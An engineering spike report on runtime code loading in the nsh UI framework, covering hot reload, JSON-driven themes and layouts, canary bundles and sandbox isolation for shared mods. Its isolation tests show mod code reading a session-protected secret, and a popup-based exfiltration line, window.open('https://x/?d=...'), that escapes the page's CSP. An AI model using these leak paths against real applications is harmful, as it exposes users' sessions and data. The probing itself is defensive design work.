# Spike 0096: can nsh reload and load app code at run time

Spec: `docs/specs/0096-nsh-runtime-loading-spike.md`. Feeds `docs/adr/0015-dev-access-and-editing-the-running-app.md`
(layers 1 and 2, the canary switch, and the owner's decision 4: any person can write and share mods).

Tags as in ADR 0004: **[run]** verified by running it, **[src]** read in the nsh source, **[docs]** read in the nsh docs,
**[nd]** not determined. Subject: nsh 0.8.0 (`01948fb`) built from source, Chromium (Playwright) on Linux, headless.
Probe apps, servers and Playwright scripts are in the scratchpad (`.../scratchpad/w96/`), not in the repository.
`apps/ui` was copied, not changed.

## Answer in short

1. **Dev hot reload** on web is state-preserving, not a full reload: 170 to 290 ms from save to screen on our app. [run]
2. **Data-driven UI works at run time.** `setTheme()` re-themes a running app from fetched JSON, and a screen can be rebuilt
   from a JSON description (94 ms). Only the Tailwind scales in `nsh.json` (and a few other build keys) are fixed at build. [run]
3. **Code can be loaded at run time on the web**: a TSX module compiled separately with `nsh build --release` was fetched,
   imported and rendered inside the running app. It needs no CSP change, but it is not a supported API and the module runs
   with the app's full authority. [run]
4. **Isolation is possible on the web today, in two ways, but not with nsh's defaults.** A sandboxed frame whose page is served
   with its own `Content-Security-Policy: sandbox ...` header, or a Worker whose script is served with `connect-src 'none'`,
   reached nothing and got no cookie, and could still draw (a frame in its own DOM, a worker through a UI tree the app renders)
   and call a mediated API. The default `WebView html=` frame leaks (popups). On desktop and mobile **a TSX app cannot isolate
   code at all today**. [run] web, [docs/src/run headless] native
5. **Desktop and mobile**: data can be re-read from disk (`fs/promises`, grant fixed at build, no folder watch, poll `stat`);
   code cannot be loaded from disk (the loader refuses everything but registered native modules and bundle chunks). [run] on the
   embedded VM through `nsh test`; the desktop and mobile hosts themselves could not be run here. [nd]
6. **Two bundles, one origin**: works under `/canary/<id>/` for assets and deep links, but the app's own router escapes the
   prefix, the session cookie and `localStorage` are shared, and the OIDC redirect lands on `/`. A **cookie-selected bundle at
   the same paths** worked better in every test. [run]

## Method and environment

- Binary: `nsh 0.8.0 (01948fb)`, `target/release/nsh` of the earlier spike (not rebuilt). `HOME` pointed at the scratch
  directory, `CARGO_INCREMENTAL=0`, ports 39601 and 39610 only, one build at a time.
- The web runtime had to be built again for this `HOME`: 4 m 59 s for the dev runtime (`nsh run`), 3 m 37 s for the release
  runtime (`nsh package`); later packages took 11 to 13 s. [run]
- The dev server was started with `nsh run App.tsx --target web --port 39601`. By default it **binds all addresses**
  (`--host 127.0.0.1` keeps it local) [docs]; it was stopped by pid at the end.
- Probe server (`server.mjs`) imitates `crates/api/src/ui.rs`: the product's `UI_CSP` copied exactly, `index.html` for
  extensionless HTML GETs, immutable cache for hashed files, a `ko_session` cookie (`HttpOnly; SameSite=Lax; Path=/`) and a
  `/v1/me` that needs it and returns a secret.
- Probe app `probe/App.tsx` (about 90 lines) with `setTheme`, a JSON layout renderer, and buttons for each experiment.

## 1. Dev hot reload

**Web: hot update in place. The window is not reloaded and unchanged components keep their state.** [run, docs]

Real UI (`apps/ui` copy, 42 files): `nsh run` printed `built App.tsx (468.4 KB js, 368.4 KB bytecode, 663ms)`; the sign-in card
was in the DOM about 5.0 s after navigation in headless Chromium on a loaded 4-core machine (includes the wasm). [run]

Each row: a file was saved while the page was open and a Dev token field held typed text. Time is save to the change being in
the DOM (Playwright polling; the server's own `rebuilt App.tsx` lines say 91 to 130 ms of that is the rebuild). [run]

| Edit | Applied | Save to DOM | Typed text in the field | Window reloaded |
|---|---|---|---|---|
| Text in the component that owns the field (`SignIn.tsx`) | yes | 173 ms | **lost** (the edited component's own signal restarts) | no |
| A class in the same component | yes | 293 ms | lost | no |
| Text in a child component (`ui/Field.tsx`) | yes | 180 ms | **kept** | no |
| `theme.json` colour | yes | 261 ms | kept | no |
| `nsh.json` `tailwind.radius.card` | yes | 169 ms | kept | no |
| `nsh.json` `capabilities` added | app restarted | about 4 s wait | lost | no (same `window`, `navigate` entry) |

This matches the docs: only edited components render again, top-level signals and navigators keep state, a changed
`capabilities` or a first import of a new nsh module reloads the whole app, and a failed build keeps the last good one. [docs]
`--release` serves minified builds without hot updates. [docs] Dev bundles are not hardened (`eval` allowed). [docs]

**Web applies every build at once** (no "Update ready" prompt); the desktop hosts show "Update ready · Reload" and apply on
click or Cmd/Ctrl+R; iOS, Android and the terminal host apply at once. A Rust app's crate change rebuilds and restarts. [docs]

**Desktop (`nsh run --target linux`) could not be run here**: no GTK 4 or WebKitGTK development files, and no host was
built or downloaded. [nd]. Mobile hosts need Xcode or the Android SDK. [nd]

## 2. Data-driven UI

**Yes, at run time, with no rebuild.** Probe: the app fetched `/data/theme.json` and `/data/layout.json` on start and on a
button; the files were edited on the server between loads. [run]

- **Theme tokens.** `setTheme({cssVars})` (from `nsh`) applied the new `accent` (`#D6336C` then `#0A8A2E`) to text and
  buttons, and a new `bg` appeared in the DOM, with no reload. `token("accent")` read the new value at once. Invalid colours
  throw a `TypeError` and keep the shown theme. [run for applying; docs for the throw] The theme is read whole, so build the
  new one from the app's own `theme.json` (import it) and change what differs. [docs]
- **What does not follow `setTheme`.** `rounded-card` (a name from `nsh.json` `tailwind.radius`) stayed 12 px after the
  token `radius-card` changed to 30 px; `rounded-(--radius-card)` followed it (30 px). So anything a person may customise must
  be written as a token class (`bg-accent`, `rounded-(--radius-card)`, `h-(--control-h)`, `text-(length:--text-body)`), not as
  a Tailwind-scale class. [run, docs]
- **Layout from JSON.** A recursive component turned `{type, class, text, children}` into `View` and `Text`. Replacing the
  JSON re-rendered in **94 ms** (click to new DOM). Classes that appear only in the data (`text-2xl`, `bg-red-500`,
  `rounded-(--radius-card)`) were resolved at run time; an unknown class (`text-bogusclass`) only logged
  `[nsh] unknown classes` and did nothing. [run]
- **Gotcha.** A component runs once. The renderer must give the tree a key (a `v` in the JSON) so a new description remounts,
  or read props reactively; my first version showed the old tree. [run]
- **Build-time only** (compiled into the bundle or the page; a packaged app cannot change them while running): the
  `tailwind` section of `nsh.json` (colours, `fontSize`, `radius`, `shadow`, `spacing`, `rem`, `breakpoints`, fonts), the
  `capabilities` grants, `id`, `web.base`, `web.host`, icons, the imported fonts and images, and which native parts are linked
  (`features`). [docs, src] In `nsh run` even `theme.json` and `tailwind` edits hot-apply, which a packaged app does not do. [run]
- **Native.** `setTheme` works on every platform [docs]. Reading the data: `fs/promises` `readFile`, `readdir`, `stat` worked in a
  granted folder and failed with `ERR_ACCESS_DENIED` outside it; there is **no `fs.watch`** (`typeof fs.watch` is
  `undefined`), so a folder is watched by polling `stat().mtimeMs`. The grant (`capabilities.fs.read`) is in `nsh.json`, so the
  folder is fixed at build (a `${dataDir}` token exists for the app's data directory). [run in `nsh test`, the embedded QuickJS VM
  headless; docs] The packaged host on a real desktop or phone was not run. [nd]

## 3. Loading code at run time on the web

**Yes.** A module fetched from the server after start was imported and rendered. [run]

How it was done and measured:

1. `nsh build Mod.tsx --release` on a separate 12-line TSX file (`ModPanel`: a `View`, two `Text`, a `signal` counter) wrote
   `bundle.js` (678 bytes), an ES module that imports `nsh:rt` and `nsh` and exports `ModPanel`.
2. The packaged app called `globalThis.__nsh_import("/mods/mod1.js")` (**undocumented**; the realm's own chunk loader, which
   resolves any URL through the browser's native `import()` and the page's import map) and rendered `ModPanel`.
   Click to rendered and interactive: **92 ms**; the counter worked (`clicked 1`). [run, src: `browser/realm.js`, `loader.js`]
3. Plain `import(spec)` with a variable also works (the bundler leaves it alone, `import(\`https://...\`)` too), but a
   **computed `import()` makes the packager link every part of nsh/base, zlib and the shader compiler**: the package went from
   6.3 MB to 18.6 MB and 12 s to 44 s, with a warning. `import("/mods/x.js")` as a literal absolute path fails the build
   (`Module not found`); the docs say only literal relative paths of the app's own modules are supported. [run, docs]

What the module can use and what it must be compiled with:

- **Bare `nsh` imports resolve to the app's facade, limited to the names the app itself imports.** A module importing
  `Text` failed (`The requested module 'nsh' does not provide an export named 'Text'`); `signal` and `mount` worked. The
  app's page lists them (`"nativeExports": {"nsh": ["host","mount","setTheme","signal","token"], "nsh/base": ["Button"]}`).
  JSX itself goes through `nsh:rt`, which was available. So a mod API needs the app to import, on purpose, every name it
  wants mods to have, and components the runtime does not link (`nsh/base` parts) are absent. [run]
- **A separately built mod re-runs nsh's setup.** Its first lines call `setup(tailwind, theme, scheme, statusBar, appInfo)`.
  Built with a `theme` in its own `nsh.json`, loading it **replaced the host's theme** (accent went from `#0a8a2e` back to the
  mod's `#3b4cca`) and the app info. Built with no `theme` or `tailwind` in `nsh.json` the host theme stayed. Class warnings
  (`unknown class rounded-card`) appear at the mod's build, because it does not know the app's tokens. [run]
- **Hardening is not a barrier here.** Release builds remove `eval` and `Function` and freeze prototypes [docs], but the
  browser's `import()` of a URL is not code from a string. [run]
- **TSX in the browser at run time** (compile in the page) exists as `nsh-playground.wasm` (`player.compileAndRun`,
  `nsh_bundler::compile_module`) but is not part of a packaged app and I did not build it. [docs] [nd]
- Hot reload of a loaded mod: a mod is loaded once per page; replacing it means importing a new URL (hashed or `?v=`). Not tested.

**CSP.** Under the product's `UI_CSP` unchanged (`script-src 'self' 'wasm-unsafe-eval' blob: 'unsafe-inline'`), a same-origin
module loads with no violation. A module from another origin would need that origin in `script-src` (and CORS) [nd].
Workers, frames and fetches are in section 4.

## 4. Isolation (the main question)

The owner's rule (ADR 0015, decision 4): a shared mod never gets the session, runs isolated, and reaches the product only
through a mod API the app mediates. Seven mod shapes were tried in the same packaged app against a server where `/v1/me`
needs the cookie. "Leaks" means the mod could read what the signed-in person can read or send data out. [run]

### 4.1 In the app's realm (the section 3 way): no isolation

The realm is a hidden same-origin iframe. A loaded module did all of this: `fetch("/v1/me")` returned `200 {"name":"ada",
"secret":"S3CRET"}` with the cookie; `window.parent.document.title` and `.body.innerText` (the app's visible text) were
readable; `parent.localStorage` was readable (nsh `Storage` lives there under `nsh:<id>:`). Only `connect-src 'self'` stopped a
request to another host. **Cannot be isolated today; trusted code only.** [run]

### 4.2 `WebView html=` (a sandboxed `srcdoc` iframe), default: isolated from the session, but with a hole

nsh draws `WebView html` as `<iframe srcdoc sandbox="allow-forms allow-popups allow-popups-to-escape-sandbox allow-modals
allow-downloads allow-scripts">`: **no `allow-same-origin`**, so the origin is opaque. The sandbox list is fixed in nsh
(`nsh.js` `op_web`) and cannot be changed from TSX. Inside it, a mod script saw: [run, src]

| Probe from inside the frame | Result |
|---|---|
| `location.origin` | `null`; `href` is `about:srcdoc` |
| `parent.document`, `document.cookie`, `localStorage` | `SecurityError` |
| `fetch("/v1/me")` (default and `credentials: "include"`) | request reached the server **without the cookie** (`Sec-Fetch-Site: cross-site`, `Origin: null`; the cookie is `SameSite=Lax`); the response was unreadable (CORS) |
| `fetch` to another host | blocked by the inherited `connect-src 'self'` |
| `new Image().src` to `/v1/img` | blocked (`default-src 'none'`) |
| `<form method=post action=/v1/form>` | blocked by `form-action 'none'` (it also navigated the mod's own frame to an error page) |
| `new Worker("/mods/worker.js")` | `SecurityError` (an opaque origin cannot load a same-origin worker) |
| `navigator.sendBeacon("/v1/beacon")` | returned `true`; the request reached the server (same origin, no cookie) |
| **`window.open("/v1/open?...")`** | **opened; the GET reached the server with the cookie** (`dest: document`) |

The last row is the hole: `allow-popups` lets a mod open any URL, so it can put data in an address (`window.open("https://x/?d=...")`)
that `connect-src` does not govern. Real browsers need a user gesture for a popup; a mod can wait for a click inside its own
frame. Also, inline `style=` attributes in the mod's HTML are refused by `style-src 'self'` (one violation logged). srcdoc
frames are not blocked by `default-src 'none'` (no `frame-src` needed). [run]

Messaging works both ways: the mod called `window.nsh.postMessage(string)` and the app received it in `onMessage`; the app
answered with `ref.postMessage(string)` and the mod got a `message` event. A mediated API with declared capabilities worked:
`search` (declared) returned a result, `read:files` (not declared) came back `capability not declared`. [run]

### 4.3 `WebView src=` on a mod page served with its own response CSP: isolated

The mod HTML was served from the server with `Content-Security-Policy: sandbox allow-scripts; default-src 'none';
script-src 'unsafe-inline'; style-src 'unsafe-inline'; connect-src 'none'; img-src 'none'; form-action 'none';
frame-src 'none'; worker-src 'none'`. The response-header `sandbox` is combined with nsh's iframe `sandbox`, so it removes
`allow-popups`. Same probes: [run]

- no request of any kind reached the server (`/__log` empty): fetch, image, beacon, form and popup were all blocked
  (`Blocked opening ... because the request was made in a sandboxed frame whose 'allow-popups' permission is not set`);
  `window.open` returned `null`; `cookie`, `localStorage`, `parent.document` were `SecurityError`.
- The mod drew its own DOM in the frame.
- **Messages to the app needed a relay.** nsh gives a `src` page no `window.nsh.postMessage`, so the mod used
  `parent.postMessage`, and a small page-host module (`nsh.json` `web.host`, a file served as `host.<digest>.js`, which obeys
  `script-src 'self'`) listened on `window` and forwarded each string with `player.hostEvent("mod", ...)`; the app got it with
  `host.on("mod")`. The app answered through `ref.postMessage`. The same capability check worked. The relay must check
  `event.source` against the frame it created and tag messages with a per-mod id; mine did not. [run, src]
- **It needed `frame-src 'self'` added to the product CSP.** Without it the frame was refused
  (`Framing ... violates ... "default-src 'none'"`). [run]
- With a `capabilities` section in `nsh.json`, a relative `src` was refused (`not granted: it names no host a grant could
  add`) and `webview.hosts` needs a host name; with no `capabilities` (as `apps/ui`) a relative URL works. [run]

### 4.4 Worker

`Worker` exists in the app's realm (`typeof Worker` is `function`) and accepts a same-origin script URL. [run]

- A plain same-origin worker **leaks**: `fetch("/v1/me")` inside it returned the secret with the cookie (`Sec-Fetch-Site:
  same-origin`). A worker has no DOM and no `localStorage`, but it has the person's network authority.
- Served with `Content-Security-Policy: connect-src 'none'; worker-src 'none'` on **the worker script's own response**, the
  same worker's `fetch` failed, and no request reached the server. The worker's policy comes from its script's response
  headers. [run]
- It drew through messages: the worker posted a UI tree as JSON and the app rendered it with its own components (the same
  renderer as layouts, `tree-from-worker-mod` was in the DOM); the same capability check worked. [run]
- A worker created from a `Blob` (allowed by `blob:` in `script-src`) would take the **page's** policy and origin, so it must
  not be used for mods. A worker can start nested workers (mine started one); `worker-src 'none'` on the response stops that. [run, docs]
- `OffscreenCanvas` drawing from a worker was not tried. [nd]

### 4.5 What a mod API would need to look like (web)

- One **string or JSON message channel per mod**, owned by the app: the app creates the frame or worker, holds its handle,
  gives it an id, and handles each request in code that has the session. The mod never receives a token, a URL with
  credentials, or a function.
- Requests `{id, method, args}` and replies `{id, result | error}`; the app checks `method` against the **manifest** the
  person approved (`search`, `read:files`, `ask`, `write:capture`, `network:<host>`) and refuses the rest
  (demonstrated: `capability not declared`).
- Drawing, two ways: (a) a **declarative tree** the app renders with its own components, theme tokens and a whitelist of
  components and props (works for frames and workers; consistent look; the mod cannot spoof the chrome if the app clips the
  tree to a labelled panel, because classes like `absolute inset-0` are otherwise allowed); (b) the mod's **own DOM** in a
  frame (works only for frames; not themed by nsh; `style-src 'self'` forbids inline style, so it ships a stylesheet file).
- Network off unless declared; `network:<host>` is then a request the **app** makes for the mod (not a `connect-src` hole).
- Served from a **path or origin the server sets headers on** (the response CSP is the isolation), never from `blob:` or
  `srcdoc` text built by the page; ideally from a separate origin so no cookie is ever ambient. Mod code is versioned by
  content hash (ADR 0015's pinning) and the hash goes in the URL.
- A mod frame or worker has no access to the app's signals; per-mod state lives in the app, keyed by mod id.

## 5. Desktop and mobile (embedded-VM targets)

I could not run the GTK host, an emulator or a simulator here. What was run is the same QuickJS VM headless through
`nsh test`, which hardens like a release build. [run headless; docs, src for the rest]

| Question | Finding |
|---|---|
| Load a **file from disk as code** at run time | **No.** `await import(path)` (absolute path, `file://`, relative) failed: `could not load module '...' (only registered native modules and bundle chunks can be imported at run time)`. `eval` is not defined and `new Function` throws `the Function constructor is disabled`. [run headless; src `nsh-js/src/modules.rs`] |
| Load a file from disk as **data** | Yes: `readFile`, `readdir`, `stat` in `capabilities.fs.read` folders; outside the grant `ERR_ACCESS_DENIED`. [run headless] |
| **Watch** a folder | No `fs.watch`; poll `stat().mtimeMs`. [run headless] |
| Run **someone else's TSX** | Only as a signed package (`.nshpkg`, `nsh/updater` OTA for the app's own code, or a host app's `runPackage`/`loadPackage`/`loadBundleFile`). OTA **replaces the app's TSX**, it does not add a mod; trust roots are fixed in the installed app; the package gets at most the installed app's capabilities. `loadBundleFile` accepts JS source only because bytecode from storage is unsafe. [docs] |
| **Separate VM per mod** | Each embedded view is "an independent engine" with its own QuickJS VM, limits (`setLimits`) and grants (`setGrantedCapabilities`), but they are made by the **host app's native code** (`NshAppView`, `NshView`, Rust `AppView`), not by TSX. `nsh-js` makes one `Context` per app; there is no Worker, no ShadowRealm and no API to start a second VM from TSX. Capabilities are per app, not per module; hardening only freezes prototypes in the shared VM. [docs, src] |
| Isolated **web view** as a mod host | `WebView html` is a separate engine (WKWebView, `android.webkit.WebView`, WebKitGTK, WebView2) with `window.nsh.postMessage` and `ref.postMessage` (strings). `capabilities.webview.hosts` limits what it may show and navigate to (frames too on Linux). The docs do not say sub-resource requests (`fetch`, images) from inline HTML are limited, and the web view has no CSP control from TSX. Whether such a mod can reach the network or the app's files was **not tested**. [docs, nd] |
| Hot reload | Hosts show "Update ready · Reload" on desktops, apply at once on iOS and Android; Rust changes restart the app. [docs] |

So on desktop and mobile there is no way, from a TSX app, to run another person's code in isolation. The ADR text for that
case stands: code mods stay personal there (the person's own code in the person's own build, as in Herdr), sharing is data.

## 6. Two bundles, one origin

Probe app built three times (nsh `web.base`, `nsh.json` `id`): prod at `/`, canary `abc` at `/canary/abc/` (same `id`),
canary `def` at `/canary/def/` (own `id`). All served by one Node server with one mount per prefix. [run]

| Check | Result |
|---|---|
| `web.base` | the page names every file under the prefix (`/canary/abc/nsh.<hash>.wasm`, `app.<hash>.js`, `host.<hash>.js`, `manifest`, `modulepreload`); **0 requests with status 400+** in every visit |
| Hashed assets | the runtime files kept the same digests across builds (wasm `3d3b1ff4b6`, runtime `b37f6323a4`); only `app.<digest>.js` and `index.html` differ between two builds of the same nsh |
| Routing | `/canary/abc/ask/deep` loaded the app (needs the per-mount `index.html` rewrite; the product server's `ui.rs` has no prefix logic and would treat `/canary/...` as a path of the prod bundle) |
| Session cookie | `Path=/` cookie was sent to all three; the cookie is shared, so the canary runs as the same session (this is the ADR's intent) |
| **Storage** | **shared when the `id` is the same**: canary `abc` read the value prod had written (`nsh:dev.spike.w96:who`) and overwrote it; canary `def` (other id) had its own key. Give each canary its own `id` or accept shared preferences. |
| **In-app addresses** | `UrlScheme.url()` returned the full URL; `UrlScheme.setUrl("/x/y")` **left the prefix** (page went to `/x/y`, the prod bundle's path). `setUrl("x/y")` (relative) stayed inside (`/canary/abc/x/y`). `state/router.ts` of `apps/ui` takes the first path segment as the screen and builds `"/" + screen`, so under a prefix every screen parses as Ask and every `go()` leaves the canary. [run on the probe, src on `apps/ui`; the real UI was not built under a prefix] |
| Sign-in redirects | OIDC returns to `/` or `/?signin_error=...` [src, ADR 0008], i.e. the prod bundle, not the prefix |

**Cookie-selected bundle at the same paths** (a variant, `web.base` `/`): the server looked for `ko_canary=1`, served that
build's `index.html` for every HTML path and its own hashed files, and fell back to prod's files for the rest. Two builds with
different `id`s: with the cookie, `/` and a deep link `/ask/deep` both showed the canary (`Probe CANARY BUILD`, key
`nsh:dev.spike.w96.k:who`); without it, the prod build; no failed requests; shared runtime files were served once. [run]
No router change, and redirects land correctly.

## 7. What nsh would need upstream

For the cases answered no or "only by luck":

| Gap | Today | Ask |
|---|---|---|
| A supported way to load a module at run time | `__nsh_import` (internal global) or a computed `import()` that links every runtime part (+12 MB) | a public `loadModule(url, { integrity })` that resolves only to a declared export surface and does not re-run `setup` (theme, app info) |
| A mod runtime that is isolated | none in TSX; web needs a hand-written relay | a first-class "remote UI" host: run a module in a Worker or a sandboxed frame with the capability grant of the mod, with nsh's own component tree streamed to the app (the engine already batches mounts as JSON) |
| `WebView` sandbox and CSP | fixed flag list incl. `allow-popups`; strings only; `src` pages get no `window.nsh` bridge; srcdoc inherits the page CSP | props for `sandbox` and `csp`, structured messages, the same bridge for `src` pages |
| Per-mod VM and grants on native | host-app only | a TSX or Rust API to start another VM with its own `capabilities` and `limits`, load a signed package into it, and exchange messages |
| Folder watch | none (`stat` polling) | `fs.watch` |
| Runtime tailwind scale | build-time only | `setTailwindTheme` or tokens for every scale |
| Base path | `setUrl` absolute paths leave `web.base` | `UrlScheme.base()` and a documented rule |
| Strict CSP (ADR 0004 G5) | JSX apps still need `'unsafe-inline' blob:`; a likely cause (not proven) is the compiled `import * as e from "nsh:rt"`, a namespace import, which `web.rs` does not link by name [src, run] | linked mode for JSX apps |
| Package signing for mods on devices | OTA is whole-app | per-mod signed packages with a per-mod grant |

## 8. What works today

| | Web | Desktop (macOS, Windows, Linux) | Mobile (iOS, Android) |
|---|---|---|---|
| Hot reload of source while developing | yes, state kept for unedited components, 170 to 290 ms [run] | yes, behind "Update ready · Reload" [docs] | yes, applied at once [docs] |
| Theme from data at run time (`setTheme`) | yes [run] | yes [docs] | yes [docs] |
| Layout from JSON at run time | yes [run] | yes (same TSX) [nd native run] | yes [nd native run] |
| Read data files at run time | `fetch` [run] | `fs/promises` in a granted folder [run headless] | same, app-private paths [docs] |
| Watch a folder | n/a | no; poll `stat` [run headless] | no |
| Load code at run time | yes, same-origin ES module, undocumented API [run] | no from disk [run headless]; signed package only [docs] | no; signed package at next cold start [docs] |
| Isolated code mod, drawing, mediated API | yes with a response-CSP frame or a locked worker, plus a relay [run] | no from TSX; host-app VMs only [docs, src] | no from TSX [docs, src]; a web view is a candidate [nd] |
| A second bundle on the same origin | yes (prefix or cookie) [run] | n/a (separate install) | n/a |

## 9. Recommendation for ADR 0015

**Layer 1 (layouts and themes as data): build it now, on all targets.** Everything it needs was shown to work with no rebuild:
`setTheme` for tokens, an app-owned renderer for layouts, validation before apply (a bad theme throws and keeps the shown one;
validate a layout against a schema of components, props and classes in the app and keep the last good one), and a re-read on
save (web: poll or an event from the server; desktop: poll `stat`). Rules to put in the spec: write every customisable style
as a token class, not a Tailwind-scale class; add number tokens for density and text size; key the rendered tree; classes in
data are free-form, so whitelist them; clip a layout to its area. Fix `nsh.json` `capabilities.fs.read` to a stable folder on
desktop. This does not wait on anything upstream.

**Layer 2 (mods): the owner's decision 4 can be met on the web, and not yet on desktop or mobile.**
- **Web:** specify a mod as a **frame mod**: manifest (capabilities, hash, author) plus an HTML/JS bundle served by the API from
  a dedicated path or origin with a response CSP of `sandbox allow-scripts; default-src 'none'; connect-src 'none'; ...`, shown
  with `WebView src`, talking through a relay in `web.host` and a message API the app mediates (4.5). It needs `frame-src 'self'`
  (or the mod origin) added to `UI_CSP`. A **worker mod with `connect-src 'none'` that returns a UI tree** is the lighter form for
  panels that need no DOM of their own. **Do not use the default `WebView html=`** for shared mods (popups), a plain same-origin
  worker, a `blob:` worker, or the in-realm `__nsh_import` for anything but the person's own code.
- **Desktop and mobile:** per the ADR's own fallback, code mods are **personal only**, loaded from the person's folder (not
  possible from a TSX app today, see section 5; it needs an embedding host or an upstream change), and **sharing is limited to
  data** (layouts, themes, keys). A web-view mod on native is the one candidate for a single mod format across targets; it
  needs a test of its network reach first. [nd]
- The in-realm loader has one proper use: the person's own mods in their own web session, or a dev build. It is trusted code
  with the full session; label it so, and still do not share it.
- Mod build rules if mods are TSX: build with no `theme` or `tailwind` in the mod's `nsh.json`; the app must import every
  nsh name the mods may use; expect no `nsh/base` parts the runtime did not link.

**Canary switch: use a cookie (or header) chosen bundle at the same paths, not a path prefix.** It kept deep links, the router
and the OIDC redirect working with no app change, shared the immutable runtime files, and needed only: each canary built with
its own `nsh.json` `id` (so `localStorage` is separate), `index.html` and `manifest.webmanifest` chosen per request from the
person's `canary` setting, files looked up in that bundle then in prod, and the audit entry when the switch is set. If the
owner prefers `/canary/<id>/`: build with `web.base`, make the router prefix-aware (relative `setUrl`, strip the prefix when
parsing), add a per-prefix `index.html` rewrite in `ui.rs`, and handle the OIDC return address. A canary UI build runs with the
person's session and the same-origin API; the CSP is the product's, so a canary can read what that person can read.

## Not determined

Desktop and mobile hosts (hot reload, `runPackage`, native web view isolation and network reach); Safari and Firefox; a
real popup blocker (headless Chromium allowed the popup); `OffscreenCanvas` from a worker; a mod frame's stylesheet file
under `style-src 'self'`; cross-origin mod hosting (`script-src` and CORS); the in-browser compiler; hot-reloading a loaded
mod; whether a JSX app can be linked for a strict CSP; the real `apps/ui` under a path prefix (probe app only); the
real server's CORS and `SameSite` settings (the probe used `SameSite=Lax`; with `SameSite=None` the sandboxed frame's
requests would carry the cookie).

## Side effects

Scratch only. Built the web runtimes for a scratch `HOME` (about 5 and 4 minutes); no change to nsh, to the proxy or the
certificates; no downloads. The dev server was started with the default bind (all addresses) on port 39601 and stopped by pid.
No repository file other than this one was written.
